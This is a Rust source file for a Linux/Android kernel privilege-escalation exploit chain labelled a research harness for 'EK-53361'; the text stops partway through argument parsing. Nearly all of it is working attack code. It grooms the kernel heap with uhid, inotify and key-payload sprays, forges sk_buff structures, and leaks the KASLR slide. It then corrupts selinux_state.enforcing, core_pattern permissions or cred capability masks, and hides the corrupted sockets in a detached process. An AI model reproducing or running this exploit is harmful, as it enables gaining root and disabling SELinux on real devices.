//! Full EK-53361 OOB chain (research harness):
//!   official GC-desync race purges the victim's queue (OOB sandwich) ->
//!   drain sandwich/groom skbs so the skbuff page returns to the buddy ->
//!   zero-value setxattr groom -> inotify event spray (kmalloc-256) with a
//!   crafted fake sk_buff -> recv(victim, MSG_OOB) -> consume_skb ->
//!   skb_shared_info.dataref decrement on core_pattern.mode (0644 -> 0643).
//!
//! The fake sk_buff is carried in the inotify event name (name[] @0x20).
//! NUL bytes are impossible in file names; they are synthesized from the
//! name's terminating NUL plus the uninitialized (zero-groomed) tail.

use crate::ffi::*;
use std::os::raw::{c_char, c_int, c_void};
use std::sync::atomic::{AtomicI32, AtomicUsize, Ordering};
use std::sync::Arc;

pub const NUM_CHAIN: usize = 1900;
const SANDWICH: usize = 31;
const GROOM_SOCKS: usize = 100;
const GROOM_SKBS: usize = 100;

/// Link-time addresses for the g142 6.12.58 build.
const LINKED_DO_NI_SYSCALL: u64 = 0xffffffc0802562e0;
const LINKED_CORE_PATTERN_MODE: u64 = 0xffffffc082633dec;
/// core_pattern char array (kallsyms on g142).
const LINKED_CORE_PATTERN: u64 = 0xffffffc082633cf8;
/// struct selinux_state.enforcing (bool @0); the 32-bit word also holds
/// initialized (1) and the policy capability bytes, so it is never 1.
/// Address from the g142 kernel profile (syms.txt is a different build and
/// was wrong for uhid_device_add_worker as well).
const LINKED_SELINUX_STATE: u64 = 0xffffffc0827e7a60;
/// uhid_event input_buf offset inside struct uhid_device (BTF type 56704):
/// devlock 0x00, running 0x30, rd_data 0x38, hid 0x48, input_buf 0x50,
/// waitq 0x1170 (waitq.head.next therefore 0x1178).
const UHID_INPUT_BUF_OFF: u64 = 0x050;
/// input2.size u16 lives at input_buf+4, report data at +6.
const UHID_INPUT_DATA_OFF: u64 = 0x056;

use crate::leak;
use std::os::unix::fs::OpenOptionsExt;

const O_CLOEXEC: i32 = 0o2000000;

/// Hold the corrupted sockets in a detached child.  The DGRAM fake skb's
/// data buffer is freed once by consume_skb() while the socket still owns
/// it; if the last fd is released in this process (normal exit, SIGPIPE from
/// a dead app pipe, or a runner's timeout kill), unix_release_sock() frees it
/// a second time and SLUB freelist hardening panics the kernel.  The keeper
/// leaves the runner's session/process group, ignores the usual termination
/// signals and closes stdio so the app's stream still reaches EOF when the
/// chain process exits.
fn keeper_loop() -> ! {
    unsafe {
        let _ = setsid();
        for sig in [1 /* SIGHUP */, 2 /* SIGINT */, 13 /* SIGPIPE */, 15 /* SIGTERM */] {
            let _ = signal(sig, 1 /* SIG_IGN */);
        }
        let fd = syscall(
            56, /* openat */
            (-100i64) as u64, /* AT_FDCWD */
            b"/dev/null\0".as_ptr() as u64,
            2u64, /* O_RDWR */
            0u64,
        ) as c_int;
        if fd >= 0 {
            let _ = dup2(fd, 0);
            let _ = dup2(fd, 1);
            let _ = dup2(fd, 2);
            if fd > 2 {
                let _ = close(fd);
            }
        }
    }
    loop {
        let ts = Timespec { sec: 3600, nsec: 0 };
        unsafe {
            let _ = nanosleep(&ts, std::ptr::null_mut());
        }
    }
}

fn spawn_keeper() -> bool {
    let pid = unsafe { fork() };
    if pid == 0 {
        keeper_loop();
    }
    pid > 0
}

struct AnchorCtx {
    a: leak::Anchor,
    slide: u64,
    uhid: u64,
}

fn leak_anchor() -> Option<AnchorCtx> {
    use std::time::Duration;
    let prof = crate::profile::get();
    let wq = prof.uhid_waitq_off;
    // Derive the anchor report indices from the profile instead of the g142
    // constants.  The profile carries waitq.head.next, not the wait_queue_head
    // base: 6.18 head.next=0x1170 (worker 0x23F0), 6.6 head.next=0x1178
    // (worker 0x2400), g142 0x1178.  The descriptor word for uhid+off sits at
    // (off - read_base_off) / 4: 6.12/6.6 base 0x58, 6.18 base 0x50.
    let base = prof.uhid_read_base_off;
    let wq_idx = ((wq.wrapping_sub(base)) / 4) as u16;
    let worker_idx = ((prof.uhid_worker_off.wrapping_add(0x18).wrapping_sub(base)) / 4) as u16;
    let idx = [
        wq_idx,
        wq_idx.wrapping_add(1),
        worker_idx,
        worker_idx.wrapping_add(1),
    ];
    for _ in 0..8 {
        let mut a = match leak::probe_multi(&idx) {
            Ok(a) => a,
            Err(_) => continue,
        };
        let hb = 3u8;
        let r = (|| -> std::io::Result<(u64, u64)> {
            let hlo = leak::multi_read_word_checked(&mut a, 1, hb, Duration::from_millis(100))?;
            let hhi = leak::multi_read_word_checked(&mut a, 2, hb, Duration::from_millis(100))?;
            let tlo = leak::multi_read_word_checked(&mut a, 3, hb, Duration::from_millis(100))?;
            let thi = leak::multi_read_word_checked(&mut a, 4, hb, Duration::from_millis(100))?;
            Ok((
                ((hhi as u64) << 32) | hlo as u64,
                ((thi as u64) << 32) | tlo as u64,
            ))
        })();
        if let Ok((heap, text)) = r {
            let u = heap.wrapping_sub(wq);
            // Profiles may carry either the worker function body or its CFI
            // jump-table entry.  The two differ by a small constant; only the
            // correct one yields a 2MB-aligned slide, so trying both is safe.
            let base = prof.worker_cfi_link;
            let links = [
                base,
                prof.worker_cfi_link_alt,
                base.wrapping_add(0xb30),
                base.wrapping_sub(0xb30),
            ];
            for link in links {
                if link == 0 {
                    continue;
                }
                let slide = text.wrapping_sub(link);
                let ok = (heap >> 48) == 0xffff
                    && (heap & 0xfff) == (wq & 0xfff)
                    && (u & 0xfff) == 0
                    && (text >> 48) == 0xffff
                    && (slide & 0x1f_ffff) == 0
                    && slide != 0;
                if ok {
                    return Some(AnchorCtx { a, slide, uhid: u });
                }
            }
        }
        a.close();
    }
    None
}

fn build_fake2(a: u64, target: u64) -> Vec<u8> {
    let prof = crate::profile::get();
    let mut f = vec![0u8; 0x100];
    put64(&mut f, 0x00, a); // next (self)
    put64(&mut f, 0x08, a); // prev (self)
    put32(&mut f, 0x44, 1); // UNIXCB(skb).consumed == len (cb@0x28 + 0x1c)
    put64(&mut f, 0x58, 1); // _skb_refdst odd -> SKB_DST_NOREF
    // destructor @0x60 = 0 (no indirect call, CFI-free)
    put32(&mut f, 0x70, 1); // len
    f[0x7e] = 1; // cloned=1 (nohdr=0, pp_recycle=0)
    // end @0xd4 (6.12/6.18) or 0xcc (6.6) = 0; the buffer is zero-filled.
    put64(&mut f, prof.skb_head_off as usize, target.wrapping_sub(0x20)); // head -> shinfo=target-0x20
    put32(&mut f, prof.skb_users_off as usize, 1); // users
    f
}

fn send_fake2(a: &mut leak::Anchor, fake: &[u8], delta: usize) -> bool {
    use std::io::Write;
    let mut buf = vec![0u8; 6 + delta + fake.len()];
    buf[0..4].copy_from_slice(&12u32.to_le_bytes()); // UHID_INPUT2
    buf[4..6].copy_from_slice(&6u16.to_le_bytes()); // report size
    buf[6] = 0x01; // report id
    buf[7] = 0x01; // InRange
    buf[6 + delta..6 + delta + fake.len()].copy_from_slice(fake);
    a.fd.write_all(&buf).is_ok()
}

fn tile(a: u64, readable: u64) -> Vec<u8> {
    let prof = crate::profile::get();
    let mut t = vec![0u8; 0x100];
    put64(&mut t, 0x00, a);
    put64(&mut t, 0x08, a); // oob_skb->prev = fake2
    put32(&mut t, 0x70, 1); // len for the copy
    // 6.6 moves sk_buff.data from 0xE0 to 0xD8; the profile carries it.
    put64(&mut t, prof.skb_data_off as usize, readable);
    t
}

/// kmalloc-256 carrier: one uhid device per blob.  uhid_dev_create2()
/// kmemdup()s the report descriptor into its own allocation before the
/// async hid_add_device worker runs; an invalid descriptor makes the
/// worker fail but the blob persists until the fd is closed.  rd_size=249
/// lands in kmalloc-256 (same order-1 / 32x256 geometry as skbuff_head_cache).
/// Probe-oracle step: MSG_PEEK does not touch oob_skb->prev, does not
/// unlink, does not bump consumed and does not consume anything; the only
/// thing it does with the dangling OOB skb is call the read actor, which the
/// `actor` kprobe logs as `datap=skb->data`.  If that datap is our target
/// the freed slot was reclaimed by the fake blob and the dangerous
/// non-PEEK read (which decrements the dataref) can be issued; if it is
/// anything else the attempt is abandoned *before* the NULL-prev check.
fn oracle_peek(victim: c_int, log: &str, target: u64, timeout_ms: u64) -> (bool, u8) {
    use std::io::{Read, Seek, SeekFrom};
    let off = std::fs::metadata(log).map(|m| m.len()).unwrap_or(0);
    let mut rb = [0u8; 1];
    unsafe {
        let _ = recv(
            victim,
            rb.as_mut_ptr() as *mut c_void,
            1,
            MSG_OOB | MSG_PEEK | MSG_DONTWAIT,
        );
    }
    // Read the per-CPU tracing buffer directly instead of waiting for the
    // userspace monitor: the main thread is pinned to CPU0 and shell is in
    // the readtracefs group, while a trace_marker flood can make a monitor
    // lag by seconds (and a stale actor line from an earlier run must not be
    // mistaken for this peek).  Find the last uurg of this process and the
    // actor line that follows it.
    let _ = log;
    let me = format!("-{} ", std::process::id());
    let deadline = mono_ns() + timeout_ms as i64 * 1_000_000;
    while mono_ns() < deadline {
        if let Ok(buf) = std::fs::read_to_string("/sys/kernel/tracing/per_cpu/cpu0/trace") {
            let mut after_uurg = false;
            let mut done = false;
            let mut hit = false;
            for line in buf.lines() {
                if !line.contains(&me) {
                    continue;
                }
                if line.contains("uurg:") {
                    after_uurg = true;
                    hit = false;
                    continue;
                }
                if after_uurg && line.contains("actor:") {
                    if let Some(v) = line.split("datap=").nth(1) {
                        let d = v.trim().parse::<u64>().unwrap_or(0);
                        hit = d == target;
                        done = true;
                        break;
                    }
                }
                if after_uurg && line.contains("uurgret:") {
                    done = true;
                    break;
                }
            }
            if done {
                return (hit, rb[0]);
            }
        }
        std::hint::spin_loop();
    }
    (false, rb[0])
}

/// struct uhid_device early field offsets (BTF type 56704).
const UHID_DEV_RD_DATA_OFF: usize = 0x38;
const UHID_DEV_HID_OFF: usize = 0x48;

/// Page-level UAF stage: the destructive read frees A (inside the anchor's
/// live uhid_device) into its kmalloc-16k slab; if that slab was otherwise
/// free it is discarded to the buddy *page* by page.  A ~0x3D00-byte
/// AF_UNIX SOCK_DGRAM datagram allocates a 16 KB skb head
/// (0x3D00 + 0x180 shinfo < 0x4000) whose data starts at object offset 0,
/// so spraying such datagrams reclaims the page with a fully controlled
/// uhid_device image.  hid stays 0, so a following UHID_CREATE2 with
/// rd_size=0 returns EINVAL when the page is ours and EALREADY (the anchor's
/// original hid) when it is not.
const UAF_FORGE_LEN: usize = 0x3D00;

fn build_forge(base: u64) -> Vec<u8> {
    let mut f = vec![0u8; UAF_FORGE_LEN];
    // The datagram data is expected to start at A = base + 0x156 (interior
    // reclaim): map absolute uhid_device offsets after A into the buffer.
    let rel = |off: usize| off - 0x156;
    // qlock @0x1188 stays 0 (unlocked); head != tail so read() does not wait
    // and instead hits uhid->outq[tail].
    f[rel(0x118c)] = 1; // head
    f[rel(0x118d)] = 0; // tail
    // outq[0] = A itself: read() copies 4380 bytes of our own datagram data
    // (proving the forged fields are live) and then kfree(A).
    put64(&mut f, rel(0x1190), base.wrapping_add(0x156));
    // report_wait @0x12c0: lock 0, list head self-pointer (for later use).
    put64(&mut f, rel(0x12c8), base.wrapping_add(0x12c8));
    put64(&mut f, rel(0x12d0), base.wrapping_add(0x12c8));
    f
}

fn trace_off_sync() {
    let p = "/data/local/tmp/ek53361_trace_off";
    let _ = std::fs::write(p, b"1");
    let t0 = mono_ns();
    while mono_ns() - t0 < 300_000_000 {
        if !std::path::Path::new(p).exists() {
            return;
        }
        std::hint::spin_loop();
    }
    // No root watcher: the trigger file is world-writable and supports the
    // disable_event action, so the harness can drop the kmem events itself.
    let a = crate::traceleak::force_disable_event("kmalloc");
    let b = crate::traceleak::force_disable_event("kmem_cache_alloc");
    println!("[chain2] trace off self-service kmalloc={a} kmem_cache_alloc={b}");
    let _ = std::fs::remove_file(p);
}

fn uafmark(s: &str) {
    use std::io::Write;
    if let Ok(mut f) = std::fs::OpenOptions::new()
        .create(true)
        .append(true)
        .open("/data/local/tmp/uaf_progress")
    {
        let _ = writeln!(f, "{} {}", mono_ns(), s);
        let _ = f.sync_data();
    }
}

fn uaf_page_probe(a: &mut leak::Anchor, forge: &[u8], socks: &[[i32; 2]]) -> bool {
    use std::os::unix::io::AsRawFd;
    let mut sent = 0usize;
    for sv in socks {
        let n = unsafe {
            send(
                sv[1],
                forge.as_ptr() as *const c_void,
                forge.len(),
                MSG_NOSIGNAL,
            )
        };
        if n == forge.len() as isize {
            sent += 1;
        }
    }
    // Non-blocking read: with the forged head/tail/outq in place this runs
    // uhid_char_read's copy_to_user(outq[tail]) + kfree(outq[tail]).
    unsafe {
        fcntl(a.fd.as_raw_fd(), F_SETFL, O_NONBLOCK);
    }
    let mut buf = vec![0u8; 4380];
    let n = unsafe {
        read(
            a.fd.as_raw_fd(),
            buf.as_mut_ptr() as *mut c_void,
            4380,
        )
    };
    let e = std::io::Error::last_os_error().raw_os_error().unwrap_or(0);
    let mut live = false;
    if n > 0 {
        let k = (n as usize).min(forge.len());
        live = buf[..k] == forge[..k];
    }
    println!(
        "[uaf] datagrams={sent}/{} read_n={n} errno={e} forged_fields_live={live}",
        socks.len()
    );
    live
}

/// UAF step 1 (same process, after a destructive hit).
///
/// The destructive read ends in `kmem_cache_free(skbuff_head_cache, A)` where
/// A is an *interior* address inside the anchor's input_buf.  SLUB takes the
/// slab that owns A (a kmalloc-16k slab holding our live uhid_device) and puts
/// A on that slab's freelist.  The next `open("/dev/uhid")` kzalloc()es a
/// 0x2420-byte uhid_device and may be handed exactly A, so the new device
/// aliases the anchor's input_buf.  If that happened, the anchor can rewrite
/// the new device's early fields (devlock..hid, all inside its input_buf).
///
/// Probe: write 1 into the first byte of the (would-be) aliased device's
/// `hid` pointer through the anchor, then UHID_CREATE2 on every freshly
/// opened fd.  uhid_dev_create2() starts with `if (uhid->hid) return
/// -EALREADY`, so only the aliased fd fails with EALREADY (114).
fn alias_probe(a: &mut leak::Anchor, a_ev_off: usize, n: usize) -> Option<usize> {
    use std::io::Write;
    const EV: usize = 4376;
    const DESC: [u8; 50] = [
        0x05, 0x01, 0x09, 0x02, 0xA1, 0x01, 0x09, 0x01, 0xA1, 0x00, 0x05, 0x09, 0x19, 0x01,
        0x29, 0x03, 0x15, 0x00, 0x25, 0x01, 0x95, 0x03, 0x75, 0x01, 0x81, 0x02, 0x95, 0x01,
        0x75, 0x05, 0x81, 0x01, 0x05, 0x01, 0x09, 0x30, 0x09, 0x31, 0x15, 0x81, 0x25, 0x7F,
        0x75, 0x08, 0x95, 0x02, 0x81, 0x06, 0xC0, 0xC0,
    ];
    if a_ev_off + UHID_DEV_HID_OFF + 1 > EV {
        println!("[uaf] a_ev_off out of range");
        return None;
    }
    let mut ev = vec![0u8; EV];
    put32(&mut ev, 0, 12);
    put_u16(&mut ev, 4, 6);
    ev[6] = 1;
    ev[7] = 1;
    ev[a_ev_off + UHID_DEV_HID_OFF] = 1;
    if a.fd.write_all(&ev).is_err() {
        println!("[uaf] anchor probe write failed");
        return None;
    }
    let mut fds = Vec::with_capacity(n);
    for _ in 0..n {
        match std::fs::OpenOptions::new()
            .read(true)
            .write(true)
            .custom_flags(O_CLOEXEC | O_NONBLOCK)
            .open("/dev/uhid")
        {
            Ok(f) => fds.push(f),
            Err(_) => break,
        }
    }
    let opened = fds.len();
    let mut ealready = 0usize;
    let mut alias = None;
    for (i, f) in fds.iter_mut().enumerate() {
        // rd_size = 0: uhid_dev_create2() returns -EINVAL *after* its
        // `if (uhid->hid) return -EALREADY` check, so a normal device fails
        // with EINVAL and the aliased one with EALREADY, without allocating
        // any hid_device/input_dev.
        let mut c = vec![0u8; EV];
        put32(&mut c, 0, 11);
        let name = b"uaf-probe";
        c[4..4 + name.len()].copy_from_slice(name);
        put_u16(&mut c, 4 + 256, 0);
        put_u16(&mut c, 4 + 258, 0x03);
        put_u32(&mut c, 4 + 260, 0x046d);
        put_u32(&mut c, 4 + 264, 0xc077);
        c[4 + 276..4 + 276 + DESC.len()].copy_from_slice(&DESC);
        match f.write_all(&c) {
            Ok(_) => {}
            Err(e) if e.raw_os_error() == Some(114) => {
                ealready += 1;
                if alias.is_none() {
                    alias = Some(i);
                }
            }
            Err(_) => {}
        }
    }
    let mut ev2 = vec![0u8; EV];
    put32(&mut ev2, 0, 12);
    put_u16(&mut ev2, 4, 6);
    ev2[6] = 1;
    ev2[7] = 1;
    let _ = a.fd.write_all(&ev2);
    println!(
        "[uaf] alias probe: opened={opened} ealready={ealready} alias_fd_index={:?}",
        alias
    );
    alias
}

/// One-shot geometry probe: measure the slab order of skbuff_head_cache
/// (by freeing a run of skbs) and of the kmalloc-256 carrier cache (by the
/// uhid rd_data spray), using the world-readable text trace as shell.
pub fn allocprobe() {
    pin_cpu(0);
    let a = crate::traceleak::enable_sys("kmem", "mm_page_alloc");
    let f = crate::traceleak::enable_sys("kmem", "mm_page_free");
    println!("[ap] alloc_en={a} free_en={f}");
    // Clear whatever the ring already held.
    let mut sink = Vec::new();
    crate::traceleak::read_all_cpus(&mut sink);
    // Phase A: skbuff_head_cache geometry.
    let mut sv = [0i32; 2];
    if unsafe { socketpair(AF_UNIX, SOCK_STREAM, 0, sv.as_mut_ptr()) } == 0 {
        for _ in 0..2000 {
            send_byte(sv[1]);
        }
        let mut b = [0u8; 1];
        for _ in 0..2000 {
            unsafe {
                let _ = recv(
                    sv[0],
                    b.as_mut_ptr() as *mut c_void,
                    1,
                    MSG_DONTWAIT,
                );
            }
        }
        unsafe {
            close(sv[0]);
            close(sv[1]);
        }
        println!("[ap] skb phase done");
    }
    // Phase B: uhid rd_data carrier geometry.
    let mut fds = preopen_uhid(4096);
    let blob = vec![0u8; 249];
    let armed = arm_uhid(&mut fds, &blob);
    println!("[ap] carriers={} armed={armed}", fds.len());
    let text = crate::traceleak::read_trace_text_cpu_cap(0, 16 << 20).unwrap_or_default();
    fn order_of(l: &str) -> Option<i32> {
        l.split("order=")
            .nth(1)?
            .split_whitespace()
            .next()?
            .parse()
            .ok()
    }
    let mut frees = std::collections::BTreeMap::<i32, usize>::new();
    let mut allocs = std::collections::BTreeMap::<i32, usize>::new();
    let mut alloc_kernel = std::collections::BTreeMap::<i32, usize>::new();
    let mut samples: Vec<String> = Vec::new();
    for l in text.lines() {
        if !l.contains("ek53361") {
            continue;
        }
        if l.contains("mm_page_free:") {
            if let Some(o) = order_of(l) {
                *frees.entry(o).or_insert(0) += 1;
            }
        } else if l.contains("mm_page_alloc:") {
            if let Some(o) = order_of(l) {
                *allocs.entry(o).or_insert(0) += 1;
                if l.contains("GFP_KERNEL") || l.contains("__GFP_RECLAIM") {
                    *alloc_kernel.entry(o).or_insert(0) += 1;
                }
                if samples.len() < 12 {
                    samples.push(l.to_string());
                }
            }
        }
    }
    println!("[ap] free_orders={frees:?}");
    println!("[ap] alloc_orders={allocs:?} kernel_like={alloc_kernel:?}");
    for s in samples {
        println!("[ap] {s}");
    }
}

fn preopen_uhid(n: usize) -> Vec<std::fs::File> {
    let mut out = Vec::with_capacity(n);
    for _ in 0..n {
        match std::fs::OpenOptions::new()
            .read(true)
            .write(true)
            .custom_flags(O_CLOEXEC | O_NONBLOCK)
            .open("/dev/uhid")
        {
            Ok(f) => out.push(f),
            Err(_) => break,
        }
    }
    out
}

/// Arm pre-opened uhid fds: UHID_CREATE2 with the crafted rd_data.  The
/// kmemdup of rd_data is the first allocation of the write and lands in
/// kmalloc-256 (same geometry as skbuff_head_cache).  The event buffer is
/// caller-supplied so the safe gate can fault it in before the release.
fn arm_uhid_into(files: &mut [std::fs::File], blob: &[u8], ev: &mut [u8; 4376]) -> usize {
    use std::io::Write;
    let mut n = 0;
    for f in files.iter_mut() {
        ev.fill(0);
        put32(&mut ev[..], 0, 11);
        let name = b"ek53361-car";
        ev[4..4 + name.len()].copy_from_slice(name);
        put_u16(&mut ev[..], 4 + 256, blob.len() as u16);
        put_u16(&mut ev[..], 4 + 258, 0x03);
        // Deliberately no real vendor/product: with 0x056a/0x0001 the
        // hid-wacom driver probes every carrier (4096 per attempt) and
        // prints seven lines per failure, flooding dmesg and burning CPU.
        // The rd_data kmemdup (the kmalloc-256 carrier) does not depend on
        // a driver binding.
        put_u32(&mut ev[..], 4 + 260, 0x1234);
        put_u32(&mut ev[..], 4 + 264, 0x5678);
        ev[4 + 276..4 + 276 + blob.len()].copy_from_slice(blob);
        if f.write_all(&ev[..]).is_ok() {
            n += 1;
        }
    }
    n
}

fn arm_uhid(files: &mut [std::fs::File], blob: &[u8]) -> usize {
    let mut ev = [0u8; 4376];
    arm_uhid_into(files, blob, &mut ev)
}

fn spray_uhid_carrier(blob: &[u8]) -> Vec<std::fs::File> {
    use std::io::Write;
    let mut out = Vec::with_capacity(2048);
    for _ in 0..2048 {
        let mut ev = vec![0u8; 4376];
        put32(&mut ev, 0, 11); // UHID_CREATE2
        let name = b"ek53361-car";
        ev[4..4 + name.len()].copy_from_slice(name);
        put_u16(&mut ev, 4 + 256, blob.len() as u16);
        put_u16(&mut ev, 4 + 258, 0x03); // bus USB
        put_u32(&mut ev, 4 + 260, 0x1234);
        put_u32(&mut ev, 4 + 264, 0x5678);
        ev[4 + 276..4 + 276 + blob.len()].copy_from_slice(blob);
        let f = match std::fs::OpenOptions::new()
            .read(true)
            .write(true)
            .custom_flags(O_CLOEXEC | O_NONBLOCK)
            .open("/dev/uhid")
        {
            Ok(f) => f,
            Err(_) => break,
        };
        let mut f = f;
        if f.write_all(&ev).is_err() {
            break;
        }
        out.push(f);
    }
    out
}

fn pipe_pages_multi(pattern: &[u8], npages: usize, ncpu: usize) -> Vec<[c_int; 2]> {
    let per = (npages / ncpu.max(1)).max(16);
    let handles: Vec<_> = (0..ncpu)
        .map(|cpu| {
            let pat = pattern.to_vec();
            std::thread::spawn(move || {
                pin_cpu(cpu);
                pipe_pages(&pat, per)
            })
        })
        .collect();
    let mut out = Vec::new();
    for h in handles {
        if let Ok(v) = h.join() {
            out.extend(v);
        }
    }
    out
}

fn pipe_pages(pattern: &[u8], npages: usize) -> Vec<[c_int; 2]> {
    let mut pipes = Vec::new();
    let mut page = vec![0u8; 4096];
    for i in 0..16 {
        page[i * 256..(i + 1) * 256].copy_from_slice(pattern);
    }
    for _ in 0..npages / 16 {
        let mut p = [0i32; 2];
        if unsafe { pipe(p.as_mut_ptr()) } != 0 {
            break;
        }
        let mut ok = true;
        for _ in 0..16 {
            let n = unsafe { write(p[1], page.as_ptr() as *const c_void, 4096) };
            if n != 4096 {
                ok = false;
                break;
            }
        }
        if ok {
            pipes.push(p);
        } else {
            unsafe {
                close(p[0]);
                close(p[1]);
            }
            break;
        }
    }
    pipes
}

/// Probe IP_ADD_MEMBERSHIP + IP_MSFILTER (ip_sf_socklist carrier) availability.
pub fn msprobe() {
    #[repr(C)]
    struct IpMreqn {
        multi: [u8; 4],
        addr: [u8; 4],
        ifindex: i32,
    }
    let fd = unsafe { socket(2, SOCK_DGRAM, 0) }; // AF_INET, SOCK_DGRAM
    if fd < 0 {
        println!("[msprobe] socket failed errno={}", std::io::Error::last_os_error());
        return;
    }
    let mreq = IpMreqn {
        multi: [239, 1, 2, 3],
        addr: [0, 0, 0, 0],
        ifindex: 0,
    };
    let r = unsafe {
        setsockopt(
            fd,
            0,  // IPPROTO_IP
            35, // IP_ADD_MEMBERSHIP
            &mreq as *const IpMreqn as *const c_void,
            std::mem::size_of::<IpMreqn>() as u32,
        )
    };
    println!("[msprobe] IP_ADD_MEMBERSHIP r={r} errno={}", std::io::Error::last_os_error());
    let n = 62usize;
    let mut buf = vec![0u8; 16 + 4 * n];
    buf[0..4].copy_from_slice(&[239, 1, 2, 3]); // multiaddr
    buf[4..8].copy_from_slice(&[0, 0, 0, 0]); // interface
    buf[8..12].copy_from_slice(&1u32.to_ne_bytes()); // MCAST_INCLUDE
    buf[12..16].copy_from_slice(&(n as u32).to_ne_bytes());
    let r = unsafe {
        setsockopt(
            fd,
            0,
            41, // IP_MSFILTER
            buf.as_ptr() as *const c_void,
            buf.len() as u32,
        )
    };
    println!("[msprobe] IP_MSFILTER r={r} errno={}", std::io::Error::last_os_error());
    unsafe { close(fd) };
}

/// State prepared BEFORE the race so that, once the purge is observed, the
/// release and the carrier spray can run back-to-back with no allocation in
/// between.
struct SafegatePrep {
    scr: crate::traceleak::RawScratch,
    sink: Vec<crate::traceleak::RawRec>,
    mine: Vec<u64>,
    chunk: Vec<crate::traceleak::RawRec>,
    evbuf: [u8; 4376],
    fresh: Vec<std::fs::File>,
    armed: usize,
    split: usize,
    ken: bool,
    /// Socketpair for the post-release skb burst that unfreezes the GC
    /// CPU's skbuff_head_cache partial list.
    burst_sock: Option<[c_int; 2]>,
}

/// Arm carriers in [from, to) of a pre-opened batch, draining the kmalloc
/// trace after each chunk so the fresh slab allocations can be identified.
fn arm_range(
    st: &mut SafegatePrep,
    blob: &[u8],
    me: i32,
    from: usize,
    to: usize,
) -> usize {
    let mut n = 0usize;
    let mut off = from;
    while off < to {
        let end = (off + 512).min(to);
        n += arm_uhid_into(&mut st.fresh[off..end], blob, &mut st.evbuf);
        off = end;
        st.chunk.clear();
        crate::traceleak::read_all_cpus_cap_scratch(&mut st.chunk, 4 << 20, &mut st.scr);
        for r in &st.chunk {
            // g142's kmalloc id has bytes_req at p+24; kernels with other
            // event ids carry the same value in req2.  Match either.
            if r.pid == me && (r.req == 249 || r.req2 == 249) {
                st.mine.push(r.ptr);
            }
        }
    }
    n
}

/// Fast kmalloc-256 hole burn.  A user key payload is allocated as
/// `sizeof(struct user_key_payload) + datalen` from plain kmalloc; with
/// datalen=232 that is exactly 256 bytes, so each `add_key` consumes one
/// kmalloc-256 slot.  Unlike the uhid pre-arm there is no device, no
/// driver probe and no ueventd traffic, so ~4000 of these cost a few tens
/// of milliseconds.  The keys stay in the process keyring for the process
/// lifetime, which is exactly what the fast gate wants: burn the pool once
/// and never refill it.
fn burn_key_payloads(n: usize) -> usize {
    let payload = [0u8; 232];
    let mut ok = 0usize;
    for i in 0..n {
        let desc = format!("ek53361b{i}");
        if crate::traceleak::add_key_user(&desc, &payload).is_some() {
            ok += 1;
        } else {
            break;
        }
    }
    ok
}

/// Drop a carrier generation on CPU1 so its kmalloc-256 frees land in CPU1's
/// slab caches instead of the CPU0 caches the spray is about to use.
fn drop_on_cpu1(v: Vec<std::fs::File>) {
    if v.is_empty() {
        return;
    }
    let h = std::thread::spawn(move || {
        pin_cpu(1);
        drop(v);
    });
    let _ = h.join();
}

/// Watch the skb:kfree_skb raw trace for the actual free of the dangling OOB
/// skb at `s`.  `sync_unix_gc_lock` only observes the GC lock release; the
/// hitlist kfree can happen later, and a fixed 10 ms sleep both overshoots
/// (S free inside a live slab for milliseconds while foreign skbs take the
/// slot) and undershoots (release before the kfree, so the emptied slab is
/// discarded later on an unknown CPU).  Returns (cpu, ms) of the record.
fn wait_kfree_skb(
    s: u64,
    scr: &mut crate::traceleak::RawScratch,
    out: &mut Vec<crate::traceleak::RawRec>,
    timeout_ms: u64,
) -> Option<(usize, u64)> {
    if s == 0 {
        return None;
    }
    let t0 = mono_ns();
    let limit = (timeout_ms as i64) * 1_000_000;
    loop {
        // The GC work is queued from the race threads pinned to CPU0/CPU1;
        // check those first, then every other CPU.
        for cpu in [0usize, 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15] {
            let mut total = 0usize;
            loop {
                let got = crate::traceleak::read_cpu_raw_into(cpu, 1 << 20, &mut scr.bufs[cpu]);
                if got == 0 {
                    break;
                }
                total += got;
                out.clear();
                crate::traceleak::parse_any(&scr.bufs[cpu][..got], cpu, out);
                if out.iter().any(|r| r.site == s) {
                    let ms = ((mono_ns() - t0) / 1_000_000) as u64;
                    return Some((cpu, ms));
                }
                if total >= (1 << 20) {
                    break;
                }
            }
        }
        if mono_ns() - t0 > limit {
            return None;
        }
    }
}

pub fn chain2(args: &[String]) {
    raise_nofile(20_000);
    let mut attempts = 30u32;
    let mut dry = false;
    let mut npages = 4096usize;
    // >0: after the sandwich frees, signal the root shrink-watcher through a
    // marker file and give it this many milliseconds to discard the emptied
    // skbuff_head_cache slabs to the buddy allocator before the spray.
    let mut gate_ms = 200u64;
    let mut unsafe_oob = false;
    let mut oracle = false;
    let mut safegate = false;
    // Read-only experiment: even a confirmed oracle hit never fires the
    // destructive non-PEEK read.
    let mut peek_only = false;
    // Decrement target: selinux_state.enforcing (default) or the
    // core_pattern ctl_table entry's mode field (0644 -> 0643).
    let mut target_name = String::from("selinux");
    // After a destructive hit, run the kmalloc-16k alias probe (UAF step 1).
    let mut uaf_probe = false;
    let mut keyhost = false;
    let mut skbhost = false;
    let mut hidleak = false;
    let mut wtarg_name = String::new();
    let mut faddr_override: u64 = 0;
    // credinfo:<T_off>,<F_off>: derive the second unlink pointer from the
    // leaked cred address.  __skb_unlink writes *(T)=F and *(F)=T-8, and the
    // high 32 bits of a cred address are a 0xffffffXX cap mask carrying
    // SETUID/SYS_MODULE/SYS_ADMIN.  With T=cred+0x44, F=cred+0x34 one hit
    // sets cap_bset.cap[0] (at 0x48) and cap_permitted.cap[0] (at 0x38)
    // together; the low halves land in the unused cap[1] words.
    let mut faddr_cred: u64 = 0;
    // Write the main-thread TID (= process PID = kprobe common_pid) here so a
    // root helper can install per-event filters before the first attempt.
    let mut pidfile: Option<String> = None;
    let mut i = 0;
    while i + 1 < args.len() {
        match args[i].as_str() {
            "--attempts" => attempts = args[i + 1].parse().unwrap_or(attempts),
            "--dry" => dry = args[i + 1].parse::<u64>().unwrap_or(0) != 0,
            "--pages" => npages = args[i + 1].parse().unwrap_or(npages),
            "--gate" => gate_ms = args[i + 1].parse().unwrap_or(0),
            "--unsafe-oob" => unsafe_oob = args[i + 1].parse::<u64>().unwrap_or(0) != 0,
            "--oracle" => oracle = args[i + 1].parse::<u64>().unwrap_or(0) != 0,
            "--safegate" => safegate = args[i + 1].parse::<u64>().unwrap_or(0) != 0,
            "--peek-only" => peek_only = args[i + 1].parse::<u64>().unwrap_or(0) != 0,
